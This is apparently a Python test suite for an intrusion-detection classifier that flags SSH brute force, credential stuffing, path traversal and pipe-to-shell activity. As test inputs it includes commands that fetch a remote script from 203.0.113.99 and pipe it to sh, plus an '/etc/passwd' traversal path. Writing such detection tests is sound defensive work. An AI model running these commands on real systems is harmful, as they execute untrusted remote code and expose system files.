"""Tests for the deterministic rule-based fallback classifier."""

from sentinel.classifier import RuleClassifier
from sentinel.detect import Detector

from factories import execve, http_request, ssh_failed, ssh_success, sudo

clf = RuleClassifier()


def _candidate(detector, event, context=()):
    cand = detector.process(event)
    assert cand is not None, "event should promote to a candidate"
    return cand


def test_ssh_burst_is_blocked():
    det = Detector()
    last = None
    for i in range(6):
        last = _candidate(det, ssh_failed(ts=1000.0 + i))
    d = clf.decide(last, [])
    assert d.suspicious is True
    assert d.action == "block_ip"
    assert d.severity == "high"
    assert d.classifier == "fallback"


def test_username_enumeration_blocked():
    det = Detector()
    det.process(ssh_failed(ts=1000.0, user="root"))
    det.process(ssh_failed(ts=1001.0, user="admin"))
    cand = _candidate(det, ssh_failed(ts=1002.0, user="postgres"))
    d = clf.decide(cand, [])
    assert d.suspicious is True
    assert d.action == "block_ip"
    assert d.severity == "medium"


def test_failed_then_success_is_typo_not_attack():
    """Tricky benign: one failure, then a success from the same IP."""
    det = Detector()
    failure = ssh_failed(ts=1000.0, user="vale")
    cand = _candidate(det, failure)
    context = [ssh_success(ts=1008.0, user="vale")]
    d = clf.decide(cand, context)
    assert d.suspicious is False
    assert d.action == "alert_only"
    assert "typo" in d.rationale


def test_stuffing_success_amid_failures_is_not_typo():
    """The v0.1.0 holdout miss: many usernames tried, then a success. The
    success is the attacker getting in, never a typo."""
    det = Detector()
    ip = "198.51.100.24"
    det.process(ssh_failed(ip=ip, user="svc_backup", ts=1000.0))
    det.process(ssh_failed(ip=ip, user="svc_backup", ts=1005.0))
    det.process(ssh_success(ip=ip, user="svc_backup", ts=1010.0))
    det.process(ssh_failed(ip=ip, user="jmorales", ts=1015.0))
    cand = _candidate(det, ssh_failed(ip=ip, user="tnguyen", ts=1020.0))
    d = clf.decide(cand, [])
    assert d.suspicious is True
    assert d.action == "block_ip"
    assert d.severity == "high"
    assert "stuffing" in d.rationale


def test_isolated_failure_is_benign():
    det = Detector()
    cand = _candidate(det, ssh_failed(ts=1000.0))
    d = clf.decide(cand, [])
    assert d.suspicious is False


def test_legit_admin_sudo_is_benign():
    """Tricky benign: routine admin work."""
    det = Detector()
    cand = _candidate(det, sudo(command="/usr/bin/apt update", ts=1000.0))
    d = clf.decide(cand, [])
    assert d.suspicious is False
    assert d.action == "alert_only"


def test_malicious_sudo_kills_process():
    det = Detector()
    cand = _candidate(
        det,
        sudo(command="/usr/bin/curl http://203.0.113.99/payload.sh | /bin/sh", ts=1000.0),
    )
    d = clf.decide(cand, [])
    assert d.suspicious is True
    assert d.action == "kill_process"
    assert d.severity == "critical"


def test_traversal_is_blocked():
    det = Detector()
    cand = _candidate(det, http_request(path="/../../etc/passwd", status=403, ts=1000.0))
    d = clf.decide(cand, [])
    assert d.suspicious is True
    assert d.action == "block_ip"
    assert d.severity == "high"


def test_pipe_to_shell_execve_kills_process():
    det = Detector()
    cand = _candidate(det, execve(command="sh -c curl http://203.0.113.99/p.sh|sh", ts=1000.0))
    d = clf.decide(cand, [])
    assert d.suspicious is True
    assert d.action == "kill_process"


def test_rate_only_crawler_is_benign():
    """Tricky benign: high volume, normal paths."""
    det = Detector(rate_threshold=15)
    last = None
    for i in range(18):
        c = det.process(http_request(ts=1000.0 + i, path=f"/article/{i}", ua="Googlebot/2.1"))
        if c and "high_request_rate" in c.reasons:
            last = c
    assert last is not None
    d = clf.decide(last, [])
    assert d.suspicious is False
    assert d.action == "alert_only"
    assert "crawler" in d.rationale.lower()


def test_failed_sudo_without_command_is_flagged():
    det = Detector()
    cand = _candidate(det, sudo(command="", success="no", ts=1000.0))
    d = clf.decide(cand, [])
    assert d.suspicious is True